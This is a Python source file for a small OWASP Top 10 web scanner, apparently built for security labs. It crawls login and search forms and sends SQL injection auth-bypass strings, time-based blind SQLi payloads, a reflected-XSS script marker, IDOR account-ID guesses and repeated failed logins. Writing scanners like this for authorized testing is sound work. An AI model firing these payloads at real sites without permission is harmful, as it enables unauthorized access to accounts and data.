"""
OWASP Top 10 Lite Scanner
Core scanning engine — each function checks one category and returns findings.

Each finding is a dict:
{
    "category": "A03: Injection",
    "severity": "High" | "Medium" | "Low" | "Info",
    "title": "short title",
    "evidence": "what we actually saw that proves it"
}
"""

import requests
import re
import time
from urllib.parse import urljoin, urlparse
from html.parser import HTMLParser

# Don't verify SSL certs for lab/test targets with self-signed certs.
# Also disable the "insecure request" warning spam this causes.
requests.packages.urllib3.disable_warnings()

TIMEOUT = 8


def safe_get(url, cookies=None, **kwargs):
    """Wrapper around requests.get that never crashes the whole scan.
    cookies: optional dict, e.g. {"session": "abc123"} — lets checks run
    as an authenticated user when a session cookie is supplied."""
    try:
        return requests.get(url, timeout=TIMEOUT, verify=False, cookies=cookies, **kwargs)
    except requests.RequestException:
        return None


def safe_post(url, data=None, cookies=None, **kwargs):
    """Same idea as safe_get, but for POST requests — needed for login
    forms and other endpoints that submit via POST rather than a query
    string (e.g. uid/passw submitted to /doLogin)."""
    try:
        return requests.post(url, data=data, timeout=TIMEOUT, verify=False,
                              cookies=cookies, **kwargs)
    except requests.RequestException:
        return None


def parse_extra_params(raw):
    """Turn a simple 'key=value&key2=value2' string into a dict.
    Used for extra form fields a POST target needs besides the one
    parameter actually being injected (e.g. passw, btnSubmit)."""
    result = {}
    if not raw:
        return result
    for pair in raw.split("&"):
        if "=" in pair:
            k, _, v = pair.partition("=")
            result[k.strip()] = v.strip()
    return result


# ---------------------------------------------------------------------------
# Auto-discovery: find real <form> fields on the target instead of making
# the person manually find and type a path/parameter every time. Crawls a
# short list of common pages, parses any forms found, and returns each
# testable field (name, type, which form it belongs to, what the form's
# OTHER fields need by default so the request stays valid).
# ---------------------------------------------------------------------------
CRAWL_PATHS = ["/", "/login.jsp", "/login", "/signin", "/search.jsp",
               "/search", "/account.jsp", "/index.jsp"]

# Input types worth injecting into — skip submit buttons, checkboxes, etc.
TESTABLE_INPUT_TYPES = {"text", "search", "password", "email", "", "tel", "url"}


class _FormParser(HTMLParser):
    """Minimal HTML form extractor — stdlib only, no extra dependency.
    Tracks <form> blocks and the <input>/<textarea> fields inside each."""

    def __init__(self):
        super().__init__()
        self.forms = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            self._current = {
                "action": attrs.get("action", ""),
                "method": attrs.get("method", "get").upper(),
                "inputs": [],
            }
        elif tag in ("input", "textarea") and self._current is not None:
            name = attrs.get("name")
            if name:
                self._current["inputs"].append({
                    "name": name,
                    "type": attrs.get("type", "text").lower(),
                    "value": attrs.get("value", ""),
                })

    def handle_endtag(self, tag):
        if tag == "form" and self._current is not None:
            self.forms.append(self._current)
            self._current = None


def discover_targets(base_url, cookies=None, crawl_paths=None):
    """
    Visits a short list of common pages, parses any <form> elements found,
    and returns one entry per testable field:
    {
        "path": "/doLogin", "method": "POST", "param": "uid",
        "other_params": {"passw": "", "btnSubmit": "Login"}  # form's other fields
    }
    Used so SQLi/blind-SQLi/XSS checks can run WITHOUT the person manually
    specifying a path and parameter — it finds real forms itself.
    """
    targets = []
    seen = set()  # dedupe identical (path, method, param) across pages
    paths = crawl_paths or CRAWL_PATHS

    for path in paths:
        resp = safe_get(base_url.rstrip("/") + path, cookies=cookies)
        if resp is None or not resp.text:
            continue

        parser = _FormParser()
        try:
            parser.feed(resp.text)
        except Exception:
            continue

        for form in parser.forms:
            action = form["action"] or path
            full_action = urljoin(base_url.rstrip("/") + path + "/", action)
            form_path = urlparse(full_action).path or "/"
            method = form["method"] or "GET"

            testable = [i for i in form["inputs"] if i["type"] in TESTABLE_INPUT_TYPES]
            if not testable:
                continue

            for field in testable:
                key = (form_path, method, field["name"])
                if key in seen:
                    continue
                seen.add(key)

                # Every OTHER field in this form becomes an "extra param"
                # with its default value, so the request stays well-formed
                # (e.g. a login form still needs passw + the submit button).
                other_params = {
                    i["name"]: (i["value"] or "test")
                    for i in form["inputs"]
                    if i["name"] != field["name"]
                }

                targets.append({
                    "path": form_path,
                    "method": method,
                    "param": field["name"],
                    "other_params": other_params,
                })

    return targets


def build_injection_request(base_url, path, param, payload, method, extra_params, cookies):
    """Send one request with `payload` in `param`, at `path`, via GET or
    POST, merged with any extra_params. Returns the response (or None)."""
    url = base_url.rstrip("/") + (path or "/")
    data = dict(extra_params or {})
    data[param or "test"] = payload

    if (method or "GET").upper() == "POST":
        return safe_post(url, data=data, cookies=cookies)
    else:
        return safe_get(url, params=data, cookies=cookies)


# ---------------------------------------------------------------------------
# 1. A01: Broken Access Control — look for exposed admin paths
# ---------------------------------------------------------------------------
COMMON_ADMIN_PATHS = [
    "admin", "administrator", "admin-panel", "admin.php",
    "wp-admin", "manage", "dashboard", "cpanel",
]


def check_access_control(base_url, cookies=None):
    findings = []

    # Check robots.txt for disclosed paths
    resp = safe_get(urljoin(base_url, "/robots.txt"), cookies=cookies)
    if resp and resp.status_code == 200:
        disallowed = re.findall(r"Disallow:\s*(\S+)", resp.text)
        sensitive = [p for p in disallowed if any(
            k in p.lower() for k in ["admin", "manage", "dashboard", "internal"])]
        if sensitive:
            findings.append({
                "category": "A01: Broken Access Control",
                "severity": "Medium",
                "title": "Sensitive path(s) disclosed in robots.txt",
                "evidence": f"Disallow entries: {', '.join(sensitive)}"
            })

    # Try common admin paths directly
    for path in COMMON_ADMIN_PATHS:
        resp = safe_get(urljoin(base_url, "/" + path), cookies=cookies)
        if resp and resp.status_code == 200:
            findings.append({
                "category": "A01: Broken Access Control",
                "severity": "High",
                "title": f"Admin-style path reachable: /{path}",
                "evidence": f"GET /{path} returned HTTP 200"
            })

    return findings


# ---------------------------------------------------------------------------
# 1b. A01: Broken Access Control — IDOR probe (requires a logged-in session)
# Given a page like /my-account?id=wiener, try swapping in other common
# id values and see if the server returns a DIFFERENT account's data
# without rejecting the request. This directly automates the IDOR
# technique used in the "User ID controlled by request parameter" lab.
# ---------------------------------------------------------------------------
COMMON_ID_GUESSES = ["carlos", "admin", "administrator", "wiener", "1", "2", "3"]


def check_idor(base_url, cookies=None, id_param=None, id_path=None):
    """
    id_path: the path containing the id parameter, e.g. "/my-account"
    id_param: the parameter name, e.g. "id"
    Both must be supplied (from the scan form) for this check to run —
    without a logged-in session and a known endpoint, IDOR can't be
    probed meaningfully from the outside.
    """
    findings = []
    if not cookies or not id_param or not id_path:
        return findings  # nothing to test without an authenticated target

    # Baseline: what does OUR OWN account page look like?
    own_url = base_url.rstrip("/") + id_path
    own_resp = safe_get(own_url, cookies=cookies)
    if own_resp is None:
        return findings
    own_length = len(own_resp.text)

    for guess in COMMON_ID_GUESSES:
        test_url = base_url.rstrip("/") + id_path + f"?{id_param}={guess}"
        resp = safe_get(test_url, cookies=cookies)
        if resp is None:
            continue

        # If a DIFFERENT id returns 200 with meaningfully different
        # content (not a login redirect, not an error page), that's
        # a strong IDOR signal — we accessed someone else's data.
        if resp.status_code == 200 and abs(len(resp.text) - own_length) > 20 \
           and "login" not in resp.url.lower():
            findings.append({
                "category": "A01: Broken Access Control (IDOR)",
                "severity": "High",
                "title": f"Possible IDOR — accessed another user's data via '{id_param}={guess}'",
                "evidence": f"GET {id_path}?{id_param}={guess} returned HTTP 200 with "
                            f"different content than our own account page "
                            f"(own: {own_length} bytes, guess: {len(resp.text)} bytes)"
            })

    return findings


# ---------------------------------------------------------------------------
# 2. A02: Cryptographic Failures — HTTPS + weak transport
# ---------------------------------------------------------------------------
def check_crypto(base_url, cookies=None):
    findings = []

    if base_url.startswith("http://"):
        findings.append({
            "category": "A02: Cryptographic Failures",
            "severity": "High",
            "title": "Site served over plain HTTP, not HTTPS",
            "evidence": f"Target URL uses http:// scheme: {base_url}"
        })
        return findings  # no point checking headers on a non-https site for this category

    resp = safe_get(base_url, cookies=cookies)
    if resp is not None:
        if "Strict-Transport-Security" not in resp.headers:
            findings.append({
                "category": "A02: Cryptographic Failures",
                "severity": "Low",
                "title": "Missing Strict-Transport-Security (HSTS) header",
                "evidence": "No Strict-Transport-Security header in response"
            })

    return findings


# ---------------------------------------------------------------------------
# 3. A03: Injection — basic SQLi probe
# ---------------------------------------------------------------------------
SQLI_PAYLOADS = ["'", "''", "' OR '1'='1", "\""]
SQL_ERROR_SIGNATURES = [
    "sql syntax", "mysql_fetch", "ORA-01756", "unclosed quotation mark",
    "SQLite/JDBCDriver", "PostgreSQL ERROR", "you have an error in your sql",
    "pg_query()", "Warning: mysql", "Microsoft OLE DB Provider for SQL Server",
]

# Auth-bypass-style payloads: these don't throw a visible DB error — they
# succeed silently by commenting out the rest of the query (the password
# check), so detection has to compare against a baseline instead of
# scanning for error text. Covers the classic admin'-- login bypass.
AUTH_BYPASS_PAYLOADS = [
    "admin'--", "admin' --", "admin'#", "admin' #", "admin'/*",
    "' OR '1'='1'--", "' OR '1'='1'#", "' OR 1=1--", "' OR 1=1#",
    "') OR ('1'='1", "admin') OR ('1'='1'--",
]

# Words a login FAILURE page commonly contains. Used as a fallback
# signal: if the baseline (deliberately wrong login) shows one of
# these, but a bypass payload's response doesn't, that's a sign the
# bypass succeeded even though both requests returned HTTP 200.
FAILURE_KEYWORDS = [
    "invalid", "incorrect", "failed", "error", "wrong", "try again",
    "unsuccessful", "not recognized", "denied",
]


def _test_sqli_target(base_url, cookies, path, param, method, extra_params):
    """Core SQLi test logic against ONE specific path+param. Returns a
    list with at most one finding (stops at the first solid hit for
    this particular field)."""
    findings = []

    # --- Mode 1: error-based detection ---
    for payload in SQLI_PAYLOADS:
        resp = build_injection_request(base_url, path, param, payload, method, extra_params, cookies)
        if resp is None:
            continue
        lower_body = resp.text.lower()
        for sig in SQL_ERROR_SIGNATURES:
            if sig.lower() in lower_body:
                findings.append({
                    "category": "A03: Injection",
                    "severity": "High",
                    "title": f"Possible SQL injection via '{param}' parameter",
                    "evidence": f"Payload `{payload}` at {method} {path} "
                                f"triggered signature '{sig}' in response"
                })
                return findings

    # --- Mode 2: auth-bypass detection ---
    # Real sites don't all signal success the same way — some redirect
    # (302), some just show a 200 with totally different page content
    # (e.g. a "Welcome" / account page instead of a login form again).
    # So we check THREE independent signals and treat any one as enough.
    baseline_resp = build_injection_request(
        base_url, path, param, "definitely_wrong_user_xyz", method, extra_params, cookies
    )
    if baseline_resp is not None:
        baseline_status = baseline_resp.status_code
        baseline_len = len(baseline_resp.text)
        baseline_lower = baseline_resp.text.lower()
        baseline_has_failure_words = any(
            w in baseline_lower for w in FAILURE_KEYWORDS
        )

        for payload in AUTH_BYPASS_PAYLOADS:
            resp = build_injection_request(base_url, path, param, payload, method, extra_params, cookies)
            if resp is None:
                continue

            resp_lower = resp.text.lower()

            # Signal A: a redirect appeared where there wasn't one before
            looks_like_redirect_success = (
                resp.status_code in (301, 302, 303)
                and baseline_status not in (301, 302, 303)
            )

            # Signal B: response body size changed drastically (new page entirely)
            big_content_shift = abs(len(resp.text) - baseline_len) > max(80, baseline_len * 0.25)

            # Signal C: baseline clearly said "failed/invalid/etc", but this
            # payload's response does NOT — even though both are HTTP 200
            lost_failure_wording = (
                baseline_has_failure_words
                and not any(w in resp_lower for w in FAILURE_KEYWORDS)
            )

            if looks_like_redirect_success or (big_content_shift and resp.status_code == baseline_status) \
               or lost_failure_wording:
                findings.append({
                    "category": "A03: Injection",
                    "severity": "High",
                    "title": f"Possible authentication bypass via SQL injection in '{param}'",
                    "evidence": f"Payload `{payload}` at {method} {path} "
                                f"returned HTTP {resp.status_code} ({len(resp.text)} bytes), "
                                f"vs baseline HTTP {baseline_status} ({baseline_len} bytes) "
                                f"for a deliberately wrong login"
                })
                return findings

    return findings


def check_injection(base_url, cookies=None, inject_path=None, inject_param=None,
                     method="GET", extra_params=None):
    """
    inject_path/inject_param: optional — where the injectable field
        actually is, e.g. inject_path="/doLogin", inject_param="uid".
        If NOT given, the check auto-discovers real <form> fields by
        crawling a few common pages (/, /login.jsp, /search.jsp, etc.)
        and tests every text field it finds, no manual lookup needed.
    method/extra_params: only used when inject_path/inject_param ARE
        given manually — ignored during auto-discovery, since each
        discovered form already knows its own method and other fields.
    """
    if isinstance(extra_params, str):
        extra_params = parse_extra_params(extra_params)

    if inject_path and inject_param:
        return _test_sqli_target(base_url, cookies, inject_path, inject_param,
                                  method, extra_params)

    # Auto-discovery mode — no manual target given
    findings = []
    targets = discover_targets(base_url, cookies=cookies)
    if not targets:
        findings.append({
            "category": "Scanner Info",
            "severity": "Info",
            "title": "SQLi auto-discovery found no testable form fields",
            "evidence": f"Crawled: {', '.join(CRAWL_PATHS)} — no <form> text/password "
                        f"fields were found on any of these pages"
        })
        return findings

    for t in targets:
        hit = _test_sqli_target(base_url, cookies, t["path"], t["param"],
                                 t["method"], t["other_params"])
        findings.extend(hit)
    if not findings:
        tested = ", ".join(f"{t['method']} {t['path']}?{t['param']}" for t in targets)
        findings.append({
            "category": "Scanner Info",
            "severity": "Info",
            "title": "SQLi checks ran but found nothing on discovered fields",
            "evidence": f"Tested: {tested}"
        })
    return findings


# ---------------------------------------------------------------------------
# 3b. A03: Injection — blind SQLi (time-based)
# Same core idea as the boolean/time-based blind SQLi labs: compare a
# "sleep if true" payload's response time against a normal baseline.
# ---------------------------------------------------------------------------
SLEEP_SECONDS = 5

TIME_BASED_PAYLOADS = [
    f"' AND (SELECT 1 FROM PG_SLEEP({SLEEP_SECONDS}))--",   # PostgreSQL
    f"' OR SLEEP({SLEEP_SECONDS})-- -",                       # MySQL
    f"'; WAITFOR DELAY '0:0:{SLEEP_SECONDS}'--",              # MSSQL
]


def check_blind_sqli(base_url, cookies=None, inject_path=None, inject_param=None,
                      method="GET", extra_params=None):
    findings = []
    if isinstance(extra_params, str):
        extra_params = parse_extra_params(extra_params)

    # Baseline timing first — need to know what "normal" looks like.
    # Use a harmless value in the same field, same path/method, for a fair comparison.
    start = time.time()
    baseline = build_injection_request(base_url, inject_path, inject_param,
                                        "baseline_value", method, extra_params, cookies)
    baseline_time = time.time() - start
    if baseline is None:
        return findings

    for payload in TIME_BASED_PAYLOADS:
        start = time.time()
        resp = build_injection_request(base_url, inject_path, inject_param,
                                        payload, method, extra_params, cookies)
        elapsed = time.time() - start

        if resp is not None and elapsed > baseline_time + (SLEEP_SECONDS - 1):
            findings.append({
                "category": "A03: Injection",
                "severity": "High",
                "title": f"Possible blind SQL injection (time-based) via '{inject_param or 'test'}'",
                "evidence": f"Payload caused a {elapsed:.1f}s response "
                            f"(baseline was {baseline_time:.1f}s) at "
                            f"{method} {inject_path or '/'} — payload: {payload}"
            })
            return findings  # one confirmed hit is enough, stop probing

    return findings


# ---------------------------------------------------------------------------
# 4. A05: Security Misconfiguration — missing security headers
# ---------------------------------------------------------------------------
EXPECTED_HEADERS = {
    "X-Frame-Options": "Medium",
    "X-Content-Type-Options": "Low",
    "Content-Security-Policy": "Medium",
}


def check_misconfiguration(base_url, cookies=None):
    findings = []
    resp = safe_get(base_url, cookies=cookies)
    if resp is None:
        return findings

    for header, severity in EXPECTED_HEADERS.items():
        if header not in resp.headers:
            findings.append({
                "category": "A05: Security Misconfiguration",
                "severity": severity,
                "title": f"Missing {header} header",
                "evidence": f"Response headers did not include {header}"
            })

    # Server header leaking version info
    server_header = resp.headers.get("Server", "")
    if re.search(r"\d", server_header):
        findings.append({
            "category": "A05: Security Misconfiguration",
            "severity": "Low",
            "title": "Server header discloses version information",
            "evidence": f"Server: {server_header}"
        })

    # --- Cookie flags: HttpOnly and Secure ---
    # HttpOnly: blocks JavaScript from reading the cookie — without it,
    # a successful XSS attack can steal the cookie outright.
    # Secure: stops the cookie being sent over plain HTTP — without it,
    # the cookie can leak over an unencrypted connection.
    raw_cookies = []
    try:
        raw_cookies = resp.raw.headers.getlist("Set-Cookie")
    except Exception:
        single = resp.headers.get("Set-Cookie")
        if single:
            raw_cookies = [single]

    SESSION_LIKE_NAMES = ["session", "auth", "token", "sid", "jwt", "login", "remember"]

    for raw in raw_cookies:
        cookie_name = raw.split("=", 1)[0].strip()
        lower_raw = raw.lower()
        has_httponly = "httponly" in lower_raw
        has_secure = "secure" in lower_raw

        looks_sensitive = any(k in cookie_name.lower() for k in SESSION_LIKE_NAMES)
        severity = "Medium" if looks_sensitive else "Low"

        if not has_httponly:
            findings.append({
                "category": "A05: Security Misconfiguration",
                "severity": severity,
                "title": f"Cookie '{cookie_name}' missing HttpOnly flag",
                "evidence": f"Set-Cookie header for '{cookie_name}' has no HttpOnly "
                            f"attribute — a successful XSS could read this cookie "
                            f"via JavaScript ({raw.strip()})"
            })

        if not has_secure and base_url.startswith("https://"):
            findings.append({
                "category": "A05: Security Misconfiguration",
                "severity": severity,
                "title": f"Cookie '{cookie_name}' missing Secure flag",
                "evidence": f"Set-Cookie header for '{cookie_name}' has no Secure "
                            f"attribute — it could be sent over an unencrypted "
                            f"HTTP connection ({raw.strip()})"
            })

    return findings


# ---------------------------------------------------------------------------
# 5. A06: Vulnerable & Outdated Components — look for old JS library versions
# ---------------------------------------------------------------------------
JS_LIBRARY_PATTERNS = {
    "jquery": re.compile(r"jquery[-.]?(\d+\.\d+\.\d+)", re.I),
    "bootstrap": re.compile(r"bootstrap[-.]?(\d+\.\d+\.\d+)", re.I),
    "angular": re.compile(r"angular[-.]?(\d+\.\d+\.\d+)", re.I),
}


def check_vulnerable_components(base_url, cookies=None):
    findings = []
    resp = safe_get(base_url, cookies=cookies)
    if resp is None:
        return findings

    for lib, pattern in JS_LIBRARY_PATTERNS.items():
        match = pattern.search(resp.text)
        if match:
            findings.append({
                "category": "A06: Vulnerable and Outdated Components",
                "severity": "Info",
                "title": f"Detected {lib} version {match.group(1)}",
                "evidence": f"Found reference to {lib} {match.group(1)} in page source — "
                            f"verify manually against known CVEs for this version"
            })

    return findings


# ---------------------------------------------------------------------------
# 6. A07: Identification and Authentication Failures — basic rate-limit probe
# ---------------------------------------------------------------------------
def check_auth_failures(base_url, cookies=None, login_path="/login", attempts=6):
    findings = []
    login_url = urljoin(base_url, login_path)

    statuses = []
    for i in range(attempts):
        resp = requests.post(
            login_url,
            data={"username": "nonexistent_test_user_xyz", "password": f"wrongpass{i}"},
            timeout=TIMEOUT, verify=False, allow_redirects=False
        )
        if resp is None:
            continue
        statuses.append(resp.status_code)

    if statuses and len(set(statuses)) == 1 and len(statuses) == attempts:
        findings.append({
            "category": "A07: Identification and Authentication Failures",
            "severity": "Medium",
            "title": "No rate-limiting or lockout detected on login endpoint",
            "evidence": f"{attempts} rapid failed login attempts to {login_path} "
                        f"all returned the same status ({statuses[0]}) — no lockout triggered"
        })

    return findings


# ---------------------------------------------------------------------------
# 7. A10: Server-Side Request Forgery (SSRF) — basic probe only
# ---------------------------------------------------------------------------
def check_ssrf(base_url, cookies=None):
    findings = []
    # Look for common parameter names that often process URLs server-side
    resp = safe_get(base_url, cookies=cookies)
    if resp is None:
        return findings

    ssrf_hint_params = ["url", "callback", "redirect", "fetch", "image", "proxy"]
    for param in ssrf_hint_params:
        if f"{param}=" in resp.text or f'name="{param}"' in resp.text:
            findings.append({
                "category": "A10: Server-Side Request Forgery (SSRF)",
                "severity": "Info",
                "title": f"Parameter '{param}' found — may process server-side URL fetches",
                "evidence": f"Page references a parameter named '{param}' — "
                            f"manually test whether the server fetches arbitrary URLs via this"
            })

    return findings


# ---------------------------------------------------------------------------
# 8. A03: Injection — Reflected XSS
# Send a unique marker as a query parameter, check if it comes back
# unescaped (i.e. still as real HTML/script) in the response.
# ---------------------------------------------------------------------------
XSS_MARKER = "xssC1aude<script>alert(1)</script>"
XSS_PARAM_NAMES = ["q", "search", "name", "query", "id", "category", "redirect"]


def _test_xss_target(base_url, cookies, path, param, method, extra_params):
    """Core XSS test logic against ONE specific path+param."""
    resp = build_injection_request(base_url, path, param, XSS_MARKER, method, extra_params, cookies)
    if resp is None:
        return []

    # If our raw, unescaped payload shows up verbatim in the HTML,
    # the app isn't encoding output — classic reflected XSS.
    if "<script>alert(1)</script>" in resp.text:
        return [{
            "category": "A03: Injection (Cross-Site Scripting)",
            "severity": "High",
            "title": f"Possible reflected XSS via '{param}' parameter",
            "evidence": f"Unescaped <script> payload sent in '{param}' at "
                        f"{method} {path} was reflected verbatim in the response HTML"
        }]
    return []


def check_xss(base_url, cookies=None, inject_path=None, inject_param=None,
               method="GET", extra_params=None):
    """
    inject_path/inject_param: optional — if given, tests ONLY that
        specific field. If NOT given, auto-discovers real <form> fields
        (same engine as check_injection) and tests every one found —
        e.g. a site's search box gets found and tested automatically,
        no need to manually look up its path/parameter name.
    """
    if isinstance(extra_params, str):
        extra_params = parse_extra_params(extra_params)

    if inject_path and inject_param:
        return _test_xss_target(base_url, cookies, inject_path, inject_param,
                                 method, extra_params)

    # Auto-discovery mode
    findings = []
    targets = discover_targets(base_url, cookies=cookies)
    if not targets:
        findings.append({
            "category": "Scanner Info",
            "severity": "Info",
            "title": "XSS auto-discovery found no testable form fields",
            "evidence": f"Crawled: {', '.join(CRAWL_PATHS)} — no <form> text fields found"
        })
        return findings

    for t in targets:
        hit = _test_xss_target(base_url, cookies, t["path"], t["param"],
                                t["method"], t["other_params"])
        findings.extend(hit)
    if not findings:
        tested = ", ".join(f"{t['method']} {t['path']}?{t['param']}" for t in targets)
        findings.append({
            "category": "Scanner Info",
            "severity": "Info",
            "title": "XSS checks ran but found nothing on discovered fields",
            "evidence": f"Tested: {tested}"
        })
    return findings


# ---------------------------------------------------------------------------
# Runner — runs selected checks, reports progress, merges results
# ---------------------------------------------------------------------------

# Registry: a stable key -> (display name, function). The key is what the
# UI uses for checkboxes; the display name is what's shown to the user;
# the function is the actual check. Order here = order checks run in.
CHECK_REGISTRY = {
    "access_control":        ("Broken Access Control",            check_access_control),
    "idor":                  ("IDOR (needs session cookie)",       check_idor),
    "crypto":                ("Cryptographic Failures",            check_crypto),
    "injection":              ("Injection (SQLi)",                  check_injection),
    "blind_sqli":             ("Injection (Blind SQLi)",            check_blind_sqli),
    "xss":                    ("Injection (XSS)",                   check_xss),
    "misconfiguration":       ("Security Misconfiguration",         check_misconfiguration),
    "vulnerable_components":  ("Vulnerable & Outdated Components",  check_vulnerable_components),
    "auth_failures":          ("Authentication Failures",           check_auth_failures),
    "ssrf":                   ("SSRF Indicators",                   check_ssrf),
}

# Default selection when nothing specific is requested — every check.
ALL_CHECK_KEYS = list(CHECK_REGISTRY.keys())


INJECTION_KEYS = {"injection", "blind_sqli", "xss"}


def run_all_checks(base_url, session_cookie=None, id_path=None, id_param=None,
                    selected_keys=None, progress_callback=None,
                    inject_path=None, inject_param=None, method="GET",
                    extra_params=None):
    """
    session_cookie: raw "name=value" string copied from Burp/browser dev tools,
                    e.g. "session=abc123". Optional — enables authenticated checks.
    id_path / id_param: only needed for the IDOR check, e.g. id_path="/my-account",
                         id_param="id" — matches the vulnerable lab's own URL shape.
    inject_path / inject_param / method / extra_params: only used by the
        SQLi, blind SQLi, and XSS checks — tells them exactly where the
        real injectable field is (found by browsing the target manually
        and checking the form's action/method and field names), instead
        of guessing a generic "test" parameter at the site root.
        e.g. inject_path="/doLogin", inject_param="uid", method="POST",
             extra_params="passw=x&btnSubmit=Login"
    selected_keys: list of CHECK_REGISTRY keys to run. None/omitted = run all.
    progress_callback: optional function called as progress_callback(done, total, label)
                        before each check starts — lets a UI show live progress.
    """
    if not base_url.startswith("http"):
        base_url = "https://" + base_url
    base_url = base_url.rstrip("/")

    cookies = None
    if session_cookie and "=" in session_cookie:
        name, _, value = session_cookie.strip().partition("=")
        cookies = {name.strip(): value.strip()}

    keys_to_run = selected_keys if selected_keys else ALL_CHECK_KEYS
    total = len(keys_to_run)

    all_findings = []
    for i, key in enumerate(keys_to_run):
        if key not in CHECK_REGISTRY:
            continue
        label, check_fn = CHECK_REGISTRY[key]

        if progress_callback:
            progress_callback(i, total, label)

        try:
            if key == "idor":
                all_findings.extend(
                    check_fn(base_url, cookies=cookies, id_param=id_param, id_path=id_path)
                )
            elif key in INJECTION_KEYS:
                all_findings.extend(
                    check_fn(base_url, cookies=cookies, inject_path=inject_path,
                              inject_param=inject_param, method=method,
                              extra_params=extra_params)
                )
            else:
                all_findings.extend(check_fn(base_url, cookies=cookies))
        except Exception as e:
            all_findings.append({
                "category": "Scanner Error",
                "severity": "Info",
                "title": f"Check '{label}' failed to run",
                "evidence": str(e)
            })

    if progress_callback:
        progress_callback(total, total, "Done")

    return all_findings


if __name__ == "__main__":
    import sys
    import json

    target = sys.argv[1] if len(sys.argv) > 1 else input("Target URL: ")
    results = run_all_checks(target)
    print(json.dumps(results, indent=2))
